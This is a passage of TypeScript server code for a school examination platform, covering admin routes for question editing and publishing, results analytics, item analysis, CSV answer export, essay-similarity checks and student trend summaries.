      subtitlesAssetId: typeof mc.subtitlesAssetId === "string" ? mc.subtitlesAssetId : q.mediaConfig?.subtitlesAssetId,
    };
  }
  if (["mcq", "multi_select", "short", "numeric", "essay", "matching", "cloze"].includes(b.answerFormat)) q.answerFormat = b.answerFormat;
  // Stamp the edit. If this question belongs to an exam with an attempt already in
  // progress, the answer to it is voided (recorded blank) at submission — see gradeAttempt.
  q.updatedAt = now();
  await db.upsert("questions", q);
  res.json({ question: q });
});

app.delete("/api/admin/questions/:id", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const q = db.data!.questions.find((x) => x.id === req.params.id && x.tenantId === tenantId);
  if (!q) return res.status(404).json({ error: "Question not found." });
  db.data!.questions = db.data!.questions.filter((x) => x.id !== req.params.id);
  await db.remove("questions", q.id);
  res.json({ ok: true });
});

// AI difficulty checker: estimate a question's difficulty band via Claude.
app.post("/api/admin/questions/:id/assess-difficulty", requirePermission("exams.edit"), async (req, res) => {
  if (!aiEnabled()) return res.status(503).json({ error: "AI is not configured. Set ANTHROPIC_API_KEY on the server to enable difficulty suggestions." });
  const q = db.data!.questions.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!q) return res.status(404).json({ error: "Question not found." });
  if (!q.prompt.trim()) return res.status(400).json({ error: "Add a question prompt first." });
  try {
    const result = await assessDifficulty(q);
    res.json(result);
  } catch (e) {
    logger.error({ err: String(e) }, "difficulty assessment failed");
    res.status(502).json({ error: "Couldn't reach the AI service right now — please try again." });
  }
});

app.post("/api/admin/exams/:id/questions/reorder", requirePermission("exams.edit"), async (req, res) => {
  const examId = req.params.id;
  const exam = db.data!.exams.find((e) => e.id === examId && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const orderedIds: string[] = req.body?.orderedIds ?? [];
  const others = db.data!.questions.filter((q) => q.examId !== examId);
  const mine = db.data!.questions.filter((q) => q.examId === examId);
  const reordered: Question[] = [];
  for (const id of orderedIds) {
    const found = mine.find((q) => q.id === id);
    if (found) reordered.push(found);
  }
  for (const q of mine) if (!orderedIds.includes(q.id)) reordered.push(q);
  db.data!.questions = [...others, ...reordered];
  // The saved order is the order the rows were written in, so rewrite the questions table only (not all of them).
  await db.writeTable("questions");
  res.json({ ok: true });
});

app.post("/api/admin/exams/:id/publish", requirePermission("exams.publish"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const publish = req.body?.publish !== false;
  if (!publish) {
    exam.status = "draft";
    await db.upsert("exams", exam);
    await recordAudit(req, "exam.unpublished", exam.title);
    return res.json({ exam });
  }
  // Only counts against the limit if it isn't already published — re-saving
  // an already-published exam (e.g. a minor edit) must never be blocked by
  // a cap that exam is already counted in.
  if (exam.status !== "published") {
    const limitError = checkUsageLimit(exam.tenantId, "activeExams");
    if (limitError) return res.status(403).json({ error: limitError });
  }
  const questions = db.data!.questions.filter((q) => q.examId === exam.id);
  const errors: string[] = [];
  if (!exam.title.trim()) errors.push("Add an examination title.");
  if (!exam.code.trim()) errors.push("Add an examination code.");
  if (questions.length === 0) errors.push("Add at least one question.");
  if (exam.questionsPerAttempt && exam.questionsPerAttempt > questions.length) {
    errors.push(`Questions per attempt (${exam.questionsPerAttempt}) exceeds the ${questions.length} question${questions.length === 1 ? "" : "s"} in this exam.`);
  }
  questions.forEach((q, i) => {
    const n = i + 1;
    if (!q.prompt.trim()) errors.push(`Question ${n}: add a question prompt.`);
    // A named, recursive helper (rather than a plain switch) so media_comprehension
    // can delegate its answer-key requirement to whatever its answerFormat already
    // needs, instead of duplicating every case's validation a second time.
    const checkAnswerKey = (t: Question["type"]) => {
      switch (t) {
        case "essay":
        case "code":
        case "file_upload":
          break; // manually graded — no answer key required
        case "matching":
          if (!(q.matchPairs ?? []).length || (q.matchPairs ?? []).some((p) => !p.left.trim() || !p.right.trim()))
            errors.push(`Question ${n}: every matching pair needs both a left prompt and a right value.`);
          break;
        case "ordering":
          if ((q.sequence ?? []).filter((s) => s.trim()).length < 2) errors.push(`Question ${n}: add at least two items to order.`);
          break;
        case "cloze":
          if (!(q.blanks ?? []).length || (q.blanks ?? []).some((b) => !b.some((a) => a.trim())))
            errors.push(`Question ${n}: every blank needs at least one accepted answer.`);
          break;
        case "hotspot":
          if (!q.imageUrl) errors.push(`Question ${n}: add an image.`);
          else if (!(q.hotspots ?? []).length) errors.push(`Question ${n}: mark at least one correct region on the image.`);
          break;
        case "multi_select":
          if (!(q.correctAnswers ?? []).length) errors.push(`Question ${n}: mark at least one correct option.`);
          else if (q.options && (q.correctAnswers ?? []).some((c) => !q.options!.includes(c))) errors.push(`Question ${n}: every correct answer must match an option.`);
          break;
        case "numeric":
          if (!q.correctAnswer.trim() || !Number.isFinite(parseFloat(q.correctAnswer))) errors.push(`Question ${n}: enter a numeric correct answer.`);
          break;
        case "short":
          if (!q.correctAnswer.trim()) errors.push(`Question ${n}: add a primary accepted answer.`);
          break;
        case "parameterized": {
          const pvs = q.paramVariables ?? [];
          if (!pvs.length) errors.push(`Question ${n}: add at least one variable.`);
          else if (pvs.some((pv) => !pv.name.trim())) errors.push(`Question ${n}: every variable needs a name.`);
          if (!q.paramFormula?.trim()) errors.push(`Question ${n}: add a formula to compute the answer.`);
          else if (pvs.length && tryEvalExpr(q.paramFormula, Object.fromEntries(pvs.map((pv) => [pv.name, (pv.min + pv.max) / 2]))) == null)
            errors.push(`Question ${n}: the formula couldn't be evaluated — check the variable names and syntax.`);
          break;
        }
        case "media_comprehension": {
          if (!q.mediaKind) { errors.push(`Question ${n}: choose a media type.`); break; }
          const hasStimulus = (q.mediaAssetIds ?? []).length > 0 || !!q.mediaExternalUrl?.trim()
            || (q.mediaKind === "passage" && (!!q.passageText?.trim() || !!q.passageGroupId));
          if (!hasStimulus) errors.push(`Question ${n}: add media (upload, an external link, or passage text).`);
          if (!q.answerFormat) errors.push(`Question ${n}: choose an answer format for this media question.`);
          else checkAnswerKey(q.answerFormat);
          break;
        }
        default: // mcq / true_false
          if (!q.correctAnswer.trim()) errors.push(`Question ${n}: mark the correct answer.`);
          else if (q.options && !q.options.includes(q.correctAnswer)) errors.push(`Question ${n}: the correct answer must match an option.`);
      }
    };
    checkAnswerKey(q.type);
  });
  if (errors.length) return res.status(400).json({ errors });
  exam.status = "published";
  await db.upsert("exams", exam);
  await recordAudit(req, "exam.published", exam.title);
  dispatchWebhook(exam.tenantId ?? null, "exam.published", { examId: exam.id, title: exam.title, code: exam.code });
  res.json({ exam });
});

// ---- admin: question bank (every question across all of this tenant's exams) ----
app.get("/api/admin/questions", requirePermission("exams.edit"), (req, res) => {
  const tenantId = currentTenantId(req);
  const questions = db.data!.questions.filter((q) => q.tenantId === tenantId).map((q) => {
    const exam = db.data!.exams.find((e) => e.id === q.examId);
    return { ...q, examTitle: exam?.title ?? "—", examCode: exam?.code ?? "", examStatus: exam?.status ?? "draft" };
  });
  // Every exam in this school (not just the ones that already have questions), so a
  // brand-new exam shows up in the bank's filter straight away, with its question count.
  const counts = new Map<string, number>();
  for (const q of questions) counts.set(q.examId, (counts.get(q.examId) ?? 0) + 1);
  const exams = db.data!.exams
    .filter((e) => e.tenantId === tenantId && !e.practice)
    .map((e) => ({ id: e.id, title: e.title || "Untitled examination", code: e.code, status: e.status, questionCount: counts.get(e.id) ?? 0 }))
    .sort((a, b) => a.title.localeCompare(b.title));
  res.json({ questions, exams });
});

// ---- admin: results & analytics ----
// Batch 4 of the permission migration (see test/permissions.test.ts):
// results.view/release/export and grading.regrade already matched GRADERS
// exactly; results.manage (new) covers the one admin-only recompute action.
app.get("/api/admin/results", requirePermission("results.view"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const usersById = new Map(db.data!.users.map((u) => [u.id, u]));
  const examsById = new Map(db.data!.exams.map((e) => [e.id, e]));
  const userName = (id: string) => usersById.get(id)?.name ?? "Candidate";
  const examOf = (id: string) => examsById.get(id);
  const submitted = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId && !examOf(a.examId)?.practice);
  const evMap = await proctorStore.forAttempts(submitted.map((a) => a.id));
  const attemptsByExam = new Map<string, typeof submitted>();
  for (const a of submitted) { const list = attemptsByExam.get(a.examId) ?? []; list.push(a); attemptsByExam.set(a.examId, list); }

  const attempts = submitted
    .map((a) => {
      const exam = examOf(a.examId);
      const ev = cleanEvents(evMap.get(a.id) ?? [], a.submittedAt);
      return {
        id: a.id,
        candidateId: a.candidateId,
        candidateName: userName(a.candidateId),
        candidateEmail: usersById.get(a.candidateId)?.email ?? "",
        examId: a.examId,
        examTitle: exam?.title ?? "Examination",
        examCode: exam?.code ?? "",
        score: a.score ?? 0,
        rawScore: a.rawScore ?? a.score ?? 0,
        letter: letterFor(a.score ?? 0, exam?.gradeBands),
        passed: a.passed ?? false,
        submittedAt: a.submittedAt,
        flagCount: flaggedCount(ev),
        integrity: scoreOf(ev),
        gradingStatus: a.gradingStatus ?? "auto_graded",
      };
    })
    .sort((x, y) => (y.submittedAt ?? "").localeCompare(x.submittedAt ?? ""));

  const scores = submitted.map((a) => a.score ?? 0);
  const resBucket = (t: string) => (["mcq", "multi_select", "true_false"].includes(t) ? "mcq" : t === "short" ? "shorts" : t === "code" ? "viva" : "written");
  const qsByExam = new Map<string, string[]>();
  for (const q of db.data!.questions) { const a = qsByExam.get(q.examId) ?? []; a.push(q.type); qsByExam.set(q.examId, a); }
  const perExam = db.data!.exams
    .map((exam) => {
      const ax = attemptsByExam.get(exam.id) ?? [];
      if (!ax.length) return null;
      const s = ax.map((a) => a.score ?? 0);
      const qtypes = qsByExam.get(exam.id) ?? [];
      const cts: Record<string, number> = { mcq: 0, shorts: 0, written: 0, viva: 0 };
      for (const qt of qtypes) cts[resBucket(qt)]++;
      const dom = Object.entries(cts).sort((a, b) => b[1] - a[1])[0];
      return {
        examId: exam.id, title: exam.title, code: exam.code,
        subject: exam.subject ?? null, status: exam.status,
        type: dom && dom[1] > 0 ? dom[0] : "mcq",
        attempts: ax.length,
        avgScore: Math.round(s.reduce((p, c) => p + c, 0) / s.length),
        passRate: Math.round((ax.filter((a) => a.passed).length / ax.length) * 100),
      };
    })
    .filter((e): e is NonNullable<typeof e> => e !== null);

  res.json({
    overview: {
      attempts: submitted.length,
      inProgress: db.data!.attempts.filter((a) => a.status === "in_progress" && a.tenantId === tenantId).length,
      passRate: submitted.length ? Math.round((submitted.filter((a) => a.passed).length / submitted.length) * 100) : 0,
      avgScore: scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : 0,
      certificates: db.data!.certificates.filter((c) => c.tenantId === tenantId).length,
      flags: attempts.reduce((s, a) => s + a.flagCount, 0),
    },
    perExam,
    attempts,
  });
});

// Results grouped by cohort (class) — each class's assigned exams with member-scoped stats.
app.get("/api/admin/results-by-cohort", requirePermission("results.view"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);
  const cohorts = db.data!.classes.filter((cls) => cls.tenantId === tenantId).map((cls) => {
    const memberSet = new Set(cls.memberIds);
    const byExam = new Map<string, { scheduledStart: string | null; assignedAt: string }>();
    for (const a of cls.assignments) {
      const existing = byExam.get(a.examId);
      if (!existing || a.assignedAt > existing.assignedAt) byExam.set(a.examId, { scheduledStart: a.scheduledStart, assignedAt: a.assignedAt });
    }
    const exams = [...byExam.entries()].map(([examId, info]) => {
      const exam = examOf(examId);
      const ax = db.data!.attempts.filter((a) => a.examId === examId && a.status === "submitted" && memberSet.has(a.candidateId));
      const scores = ax.map((a) => a.score ?? 0);
      const avgScore = scores.length ? Math.round(scores.reduce((s, v) => s + v, 0) / scores.length) : 0;
      const passRate = ax.length ? Math.round((ax.filter((a) => a.passed).length / ax.length) * 100) : 0;
      return { examId, title: exam?.title ?? "Examination", code: exam?.code ?? "", scheduledStart: info.scheduledStart, submitted: ax.length, avgScore, passRate };
    });
    const examIds = new Set(byExam.keys());
    const allAttempts = db.data!.attempts.filter((a) => a.status === "submitted" && memberSet.has(a.candidateId) && examIds.has(a.examId));
    const allScores = allAttempts.map((a) => a.score ?? 0);
    const avgScore = allScores.length ? Math.round(allScores.reduce((s, v) => s + v, 0) / allScores.length) : 0;
    const passRate = allAttempts.length ? Math.round((allAttempts.filter((a) => a.passed).length / allAttempts.length) * 100) : 0;
    const lastActivity = allAttempts.reduce<string | null>((max, a) => (a.submittedAt && (!max || a.submittedAt > max) ? a.submittedAt : max), null);
    return { id: cls.id, name: cls.name, code: cls.code ?? "", memberCount: cls.memberIds.length, examCount: exams.length, avgScore, passRate, lastActivity, exams };
  });
  res.json({ cohorts });
});

// Item analysis: per-question correct-rate, difficulty and discrimination for an exam.
app.get("/api/admin/exams/:id/item-analysis", requirePermission("results.view"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const questions = db.data!.questions.filter((q) => q.examId === exam.id);
  const submitted = db.data!.attempts.filter((a) => a.examId === exam.id && a.status === "submitted");
  const ansMap = await answerStore.forAttempts(submitted.map((a) => a.id));

  // Top / bottom third by overall score → discrimination index per question.
  const ranked = [...submitted].sort((a, b) => (b.score ?? 0) - (a.score ?? 0));
  const tier = Math.max(1, Math.floor(ranked.length / 3));
  const topSet = new Set(ranked.slice(0, tier).map((a) => a.id));
  const botSet = new Set(ranked.slice(-tier).map((a) => a.id));

  const items = questions.map((q) => {
    let answered = 0, correct = 0, pts = 0, topC = 0, topN = 0, botC = 0, botN = 0;
    for (const a of submitted) {
      const ans = (ansMap.get(a.id) ?? []).find((x) => x.questionId === q.id);
      if (!ans || (ans.value ?? "") === "") continue;
      answered++;
      const ok = ans.correct === true;
      if (ok) correct++;
      pts += ans.awardedPoints ?? (ok ? q.points : 0);
      if (topSet.has(a.id)) { topN++; if (ok) topC++; }
      if (botSet.has(a.id)) { botN++; if (ok) botC++; }
    }
    const correctRate = answered ? Math.round((correct / answered) * 100) : null;
    const difficulty = correctRate === null ? null : correctRate >= 70 ? "easy" : correctRate >= 40 ? "medium" : "hard";
    const discrimination = topN && botN ? Math.round(((topC / topN) - (botC / botN)) * 100) / 100 : null;
    // Distractor analysis: per-option pick rate for choice questions.
    let distractors: { option: string; picks: number; pct: number; correct: boolean }[] | null = null;
    if (q.type === "mcq" || q.type === "true_false" || q.type === "multi_select") {
      const opts = q.options ?? [];
      const counts = new Map<string, number>(opts.map((o) => [o, 0]));
      for (const a of submitted) {
        const ans = (ansMap.get(a.id) ?? []).find((x) => x.questionId === q.id);
        if (!ans?.value) continue;
        const picks = q.type === "multi_select" ? parseMultiValue(ans.value) : [ans.value];
        for (const p of picks) if (counts.has(p)) counts.set(p, (counts.get(p) ?? 0) + 1);
      }
      const correctSet = new Set((q.type === "multi_select" ? (q.correctAnswers ?? []) : [q.correctAnswer]));
      distractors = opts.map((o) => ({ option: o, picks: counts.get(o) ?? 0, pct: answered ? Math.round(((counts.get(o) ?? 0) / answered) * 100) : 0, correct: correctSet.has(o) }));
    }
    return {
      id: q.id, prompt: q.prompt, type: q.type, points: q.points, sectionId: q.sectionId ?? null,
      answered, correct, correctRate, avgPoints: answered ? Math.round((pts / answered) * 10) / 10 : null,
      difficulty, discrimination, distractors, tags: q.tags ?? [],
    };
  });

  // Topic Performance: the same per-question answered/correct counts above,
  // rolled up by the question's own topic tags (shared/types.ts's
  // Question.tags — already used for blueprint assembly, so this adds no new
  // question metadata). A question with several tags contributes to each;
  // sorted weakest-first to match the spec's "identify weak teaching areas
  // immediately." Empty when no question on this exam has any tag.
  const topicStat = new Map<string, { answered: number; correct: number; items: number }>();
  for (const it of items) {
    for (const tag of it.tags) {
      const st = topicStat.get(tag) ?? { answered: 0, correct: 0, items: 0 };
      st.answered += it.answered; st.correct += it.correct; st.items += 1;
      topicStat.set(tag, st);
    }
  }
  const topics = [...topicStat.entries()]
    .map(([topic, st]) => ({ topic, items: st.items, answered: st.answered, correctRate: st.answered ? Math.round((st.correct / st.answered) * 100) : null }))
    .sort((a, b) => (a.correctRate ?? 101) - (b.correctRate ?? 101));

  // Cronbach's alpha — internal-consistency reliability across items.
  const variance = (xs: number[]) => {
    if (xs.length < 2) return 0;
    const m = xs.reduce((s, x) => s + x, 0) / xs.length;
    return xs.reduce((s, x) => s + (x - m) ** 2, 0) / xs.length; // population variance
  };
  let alpha: number | null = null;
  const k = questions.length;
  if (k >= 2 && submitted.length >= 2) {
    const itemScores = questions.map((q) => submitted.map((a) => (ansMap.get(a.id) ?? []).find((x) => x.questionId === q.id)?.awardedPoints ?? 0));
    const totals = submitted.map((_, ai) => itemScores.reduce((s, col) => s + col[ai], 0));
    const sumItemVar = itemScores.reduce((s, col) => s + variance(col), 0);
    const totalVar = variance(totals);
    if (totalVar > 0) alpha = Math.round((k / (k - 1)) * (1 - sumItemVar / totalVar) * 100) / 100;
  }

  res.json({ exam: { id: exam.id, title: exam.title, code: exam.code }, attempts: submitted.length, items, alpha, topics });
});

// Every candidate's answer to one specific question, side by side — the
// per-question counterpart to the per-attempt review screen. Item Analysis
// already shows aggregate stats per question (correct rate, option-pick
// breakdown); this is the drill-down for actually reading what everyone
// wrote, without opening each attempt one at a time. Respects double-blind
// grading (isAnonymized/anonLabel) exactly like the attempt review route.
app.get("/api/admin/exams/:id/questions/:qid/responses", requirePermission("results.view"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const question = db.data!.questions.find((q) => q.id === req.params.qid && q.examId === exam.id);
  if (!question) return res.status(404).json({ error: "Question not found." });
  const submitted = db.data!.attempts.filter((a) => a.examId === exam.id && a.status === "submitted");
  const ansMap = await answerStore.forAttempts(submitted.map((a) => a.id));

  const responses = submitted
    .map((a) => {
      const ans = (ansMap.get(a.id) ?? []).find((x) => x.questionId === question.id);
      const answered = !!ans && (ans.value ?? "") !== "";
      const anon = isAnonymized(a, exam);
      const candidate = db.data!.users.find((u) => u.id === a.candidateId);
      return {
        attemptId: a.id,
        candidateName: anon ? anonLabel(a.id) : (candidate?.name ?? "Candidate"),
        anonymous: anon,
        answered,
        answer: answered ? displayAnswer(question, ans!.value) : null,
        correct: ans?.correct ?? false,
        awardedPoints: ans?.awardedPoints ?? 0,
        needsReview: ans?.needsReview ?? false,
        feedback: ans?.feedback ?? null,
        submittedAt: a.submittedAt,
      };
    })
    .sort((a, b) => (a.submittedAt ?? "").localeCompare(b.submittedAt ?? ""));

  res.json({
    exam: { id: exam.id, title: exam.title, code: exam.code },
    question: { id: question.id, prompt: question.prompt, type: question.type, points: question.points, correctAnswer: displayCorrect(question) },
    total: submitted.length,
    answered: responses.filter((r) => r.answered).length,
    responses,
  });
});

// Full answer sheet: every candidate as a row, every question as a column —
// the "export everyone's answer to everything at once" counterpart to the
// single-question view above (mirrors what a form-response tool would call
// "open in a spreadsheet": one row per respondent, one column per question).
app.get("/api/admin/exams/:id/answers.csv", requirePermission("results.export"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const questions = db.data!.questions.filter((q) => q.examId === exam.id);
  const submitted = db.data!.attempts.filter((a) => a.examId === exam.id && a.status === "submitted");
  const ansMap = await answerStore.forAttempts(submitted.map((a) => a.id));

  const headers = [
    "Student", "Email", "Score", "Result", "Grading",
    ...questions.map((q, i) => `Q${i + 1}: ${q.prompt.replace(/\s+/g, " ").trim().slice(0, 80)}`),
  ];
  const rows = submitted
    .sort((a, b) => (a.submittedAt ?? "").localeCompare(b.submittedAt ?? ""))
    .map((a) => {
      const anon = isAnonymized(a, exam);
      const candidate = db.data!.users.find((u) => u.id === a.candidateId);
      const answers = ansMap.get(a.id) ?? [];
      const answerCells = questions.map((q) => {
        const ans = answers.find((x) => x.questionId === q.id);
        return ans && (ans.value ?? "") !== "" ? displayAnswer(q, ans.value) : "";
      });
      return [
        anon ? anonLabel(a.id) : (candidate?.name ?? "Candidate"),
        anon ? "" : (candidate?.email ?? ""),
        a.score ?? 0,
        a.passed ? "Pass" : "Fail",
        a.gradingStatus ?? "auto_graded",
        ...answerCells,
      ];
    });
  sendCsv(res, `${exam.code || exam.id}-answers.csv`, toCsv(headers, rows));
});

// Essay similarity: flag pairs of candidates whose written answers are highly similar.
app.get("/api/admin/exams/:id/similarity", requirePermission("results.view"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const questions = db.data!.questions.filter((q) => q.examId === exam.id && (q.type === "essay" || q.type === "short" || q.type === "code"));
  const submitted = db.data!.attempts.filter((a) => a.examId === exam.id && a.status === "submitted");
  const ansMap = await answerStore.forAttempts(submitted.map((a) => a.id));
  const nameOf = (id: string) => db.data!.users.find((u) => u.id === id)?.name ?? "Candidate";
  const THRESHOLD = 0.6, MIN_LEN = 40;
  const pairs: { questionId: string; prompt: string; type: string; a: string; b: string; aAttempt: string; bAttempt: string; similarity: number }[] = [];
  for (const q of questions) {
    const entries = submitted
      .map((a) => {
        const text = ((ansMap.get(a.id) ?? []).find((x) => x.questionId === q.id)?.value ?? "").trim();
        return text.length >= MIN_LEN ? { candidateId: a.candidateId, attemptId: a.id, tg: trigrams(text) } : null;
      })
      .filter((e): e is { candidateId: string; attemptId: string; tg: Set<string> } => !!e);
    for (let i = 0; i < entries.length; i++) {
      for (let j = i + 1; j < entries.length; j++) {
        if (entries[i].candidateId === entries[j].candidateId) continue;
        const sim = jaccard(entries[i].tg, entries[j].tg);
        if (sim >= THRESHOLD) pairs.push({ questionId: q.id, prompt: q.prompt, type: q.type, a: nameOf(entries[i].candidateId), b: nameOf(entries[j].candidateId), aAttempt: entries[i].attemptId, bAttempt: entries[j].attemptId, similarity: Math.round(sim * 100) });
      }
    }
  }
  pairs.sort((x, y) => y.similarity - x.similarity);
  res.json({ exam: { id: exam.id, title: exam.title, code: exam.code }, scannedQuestions: questions.length, attempts: submitted.length, threshold: Math.round(THRESHOLD * 100), pairs });
});

// Cohort & term-over-term comparison + at-risk student flagging.
app.get("/api/admin/analytics/cohorts", requirePermission("results.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);
  const submitted = db.data!.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId && !examOf(a.examId)?.practice);
  const sc = (a: Attempt) => a.score ?? 0;
  const avg = (xs: number[]) => (xs.length ? Math.round(xs.reduce((s, x) => s + x, 0) / xs.length) : null);
  const passRate = (ax: Attempt[]) => (ax.length ? Math.round((ax.filter((a) => a.passed).length / ax.length) * 100) : null);

  // Cohorts = classes.
  const cohorts = db.data!.classes
    .filter((c) => c.tenantId === tenantId)
    .map((c) => {
      const members = new Set(c.memberIds);
      const ax = submitted.filter((a) => members.has(a.candidateId));
      return { id: c.id, name: c.name, members: c.memberIds.length, attempts: ax.length, avgScore: avg(ax.map(sc)), passRate: passRate(ax) };
    })
    .filter((c) => c.members > 0);

  // Term-over-term = academic years (by submittedAt window), else last 6 calendar months.
  const years = db.data!.academicYears.filter((y) => y.tenantId === tenantId && y.startDate && y.endDate);
  let terms: { label: string; attempts: number; avgScore: number | null; passRate: number | null }[];
  if (years.length) {
    terms = years
      .sort((a, b) => (a.startDate ?? "").localeCompare(b.startDate ?? ""))
      .map((y) => {
        const ax = submitted.filter((a) => a.submittedAt && a.submittedAt >= y.startDate! && a.submittedAt <= y.endDate!);
        return { label: y.name, attempts: ax.length, avgScore: avg(ax.map(sc)), passRate: passRate(ax) };
      });
  } else {
    const buckets = new Map<string, Attempt[]>();
    for (const a of submitted) {
      if (!a.submittedAt) continue;
      const key = a.submittedAt.slice(0, 7); // YYYY-MM
      (buckets.get(key) ?? buckets.set(key, []).get(key)!).push(a);
    }
    terms = [...buckets.entries()]
      .sort((x, y) => x[0].localeCompare(y[0]))
      .slice(-6)
      .map(([key, ax]) => {
        const dt = new Date(key + "-01");
        return { label: dt.toLocaleString(undefined, { month: "short", year: "2-digit" }), attempts: ax.length, avgScore: avg(ax.map(sc)), passRate: passRate(ax) };
      });
  }

  // At-risk students.
  const byStudent = new Map<string, Attempt[]>();
  for (const a of submitted) (byStudent.get(a.candidateId) ?? byStudent.set(a.candidateId, []).get(a.candidateId)!).push(a);
  const atRisk: { candidateId: string; name: string; attempts: number; avgScore: number; lastScore: number; fails: number; level: "high" | "medium"; reasons: string[] }[] = [];
  for (const [cid, list] of byStudent) {
    const sorted = [...list].sort((a, b) => (a.submittedAt ?? "").localeCompare(b.submittedAt ?? ""));
    const scores = sorted.map(sc);
    const mean = scores.reduce((s, x) => s + x, 0) / scores.length;
    const fails = sorted.filter((a) => a.passed === false).length;
    const last = scores[scores.length - 1];
    const reasons: string[] = [];
    let level: "high" | "medium" | null = null;
    if (mean < 40) { level = "high"; reasons.push("Average below 40%"); }
    else if (mean < 55) { level = "medium"; reasons.push("Average below 55%"); }
    if (fails >= 2) { level = "high"; reasons.push(`${fails} failed exams`); }
    if (scores.length >= 2 && last < scores[0] - 15) { level = level ?? "medium"; reasons.push("Scores declining"); }
    if (level) atRisk.push({ candidateId: cid, name: db.data!.users.find((u) => u.id === cid)?.name ?? "Student", attempts: sorted.length, avgScore: Math.round(mean), lastScore: last, fails, level, reasons });
  }
  atRisk.sort((a, b) => (a.level === b.level ? a.avgScore - b.avgScore : a.level === "high" ? -1 : 1));

  res.json({ cohorts, terms, atRisk });
});

/** Character-trigram set for fuzzy text-similarity comparison. */
function trigrams(s: string): Set<string> {
  const t = s.toLowerCase().replace(/\s+/g, " ").trim().slice(0, 5000);
  const set = new Set<string>();
  for (let i = 0; i < t.length - 2; i++) set.add(t.slice(i, i + 3));
  return set;
}
/** Jaccard similarity (0..1) of two trigram sets. */
function jaccard(a: Set<string>, b: Set<string>): number {
  if (!a.size || !b.size) return 0;
  let inter = 0;
  for (const x of a) if (b.has(x)) inter++;
  return inter / (a.size + b.size - inter);
}

/** Grade points (4.0 scale) from a percentage score. */
function gradePoints(score: number): number { return score >= 80 ? 4 : score >= 70 ? 3 : score >= 60 ? 2 : score >= 50 ? 1 : 0; }
/** Cumulative GPA (4.0) across a student's exam scores, or null if none. */
function cumulativeGpa(scores: number[]): number | null {
  if (!scores.length) return null;
  return Math.round((scores.reduce((s, x) => s + gradePoints(x), 0) / scores.length) * 100) / 100;
}

/** Least-squares slope (points per exam) over an evenly-spaced score series. */
function regressionSlope(ys: number[]): number {
  const n = ys.length;
  if (n < 2) return 0;
  const mx = (n - 1) / 2;
  const my = ys.reduce((s, y) => s + y, 0) / n;
  let num = 0, den = 0;
  for (let i = 0; i < n; i++) { num += (i - mx) * (ys[i] - my); den += (i - mx) ** 2; }
  return den === 0 ? 0 : Math.round((num / den) * 100) / 100;
}

/** Cross-subject performance trend for a student (drives the trend infographic + summary). */
function buildStudentTrend(candidateId: string): import("../shared/types.ts").StudentTrend {
  const examOf = (id: string) => db.data!.exams.find((e) => e.id === id);
  const subjectOf = (id: string) => (examOf(id)?.subject?.trim() || "General");
  const attempts = db.data!.attempts
    .filter((a) => a.candidateId === candidateId && a.status === "submitted" && a.score != null && !examOf(a.examId)?.practice)
    .sort((a, b) => (a.submittedAt ?? "").localeCompare(b.submittedAt ?? ""));

  const points = attempts.map((a) => ({ score: a.score ?? 0, at: a.submittedAt, subject: subjectOf(a.examId), examTitle: examOf(a.examId)?.title ?? "Examination" }));

  // Overall: second-half average minus first-half average.
  const all = points.map((p) => p.score);
  const half = Math.floor(all.length / 2);
  const firstAvg = half ? all.slice(0, half).reduce((s, x) => s + x, 0) / half : (all[0] ?? 0);
  const secondAvg = half ? all.slice(all.length - half).reduce((s, x) => s + x, 0) / half : (all[all.length - 1] ?? 0);
  const delta = all.length >= 2 ? Math.round(secondAvg - firstAvg) : 0;
  const overall = { trend: (delta >= 3 ? "up" : delta <= -3 ? "down" : "flat") as "up" | "flat" | "down", delta };

  // Per subject.
  const bySubject = new Map<string, number[]>();
  for (const pt of points) (bySubject.get(pt.subject) ?? bySubject.set(pt.subject, []).get(pt.subject)!).push(pt.score);
  const subjects = [...bySubject.entries()].map(([subject, scores]) => {
    const avg = Math.round(scores.reduce((s, x) => s + x, 0) / scores.length);
    const slope = regressionSlope(scores);
    const trend: import("../shared/types.ts").SubjectTrend["trend"] =
      scores.length < 2 ? "single" : slope >= 1.5 ? "improving" : slope <= -1.5 ? "declining" : "steady";
    return { subject, attempts: scores.length, avg, best: Math.max(...scores), first: scores[0], last: scores[scores.length - 1], slope, trend, scores };
  }).sort((a, b) => b.avg - a.avg);

  // Statistical summary.
  let summary: string;
  if (subjects.length === 0) {
    summary = "No completed examinations yet, so there is no trend to report.";
  } else {
    const strongest = subjects[0];
    const weakest = subjects[subjects.length - 1];
    const declining = subjects.filter((s) => s.trend === "declining");
    const dirWord = overall.trend === "up" ? `up ${delta}%` : overall.trend === "down" ? `down ${Math.abs(delta)}%` : "broadly steady";
    const parts: string[] = [];
    parts.push(`Strongest in ${strongest.subject} (avg ${strongest.avg}%${strongest.trend !== "single" ? `, ${strongest.trend}` : ""}).`);
    if (subjects.length > 1) parts.push(`Weakest in ${weakest.subject} (avg ${weakest.avg}%${weakest.trend !== "single" ? `, ${weakest.trend}` : ""}).`);
    if (all.length >= 2) parts.push(`Overall trend is ${dirWord} versus the first half.`);
    parts.push(declining.length > 0 ? `${declining.length} subject${declining.length === 1 ? "" : "s"} flagged for attention.` : `No subjects are declining.`);
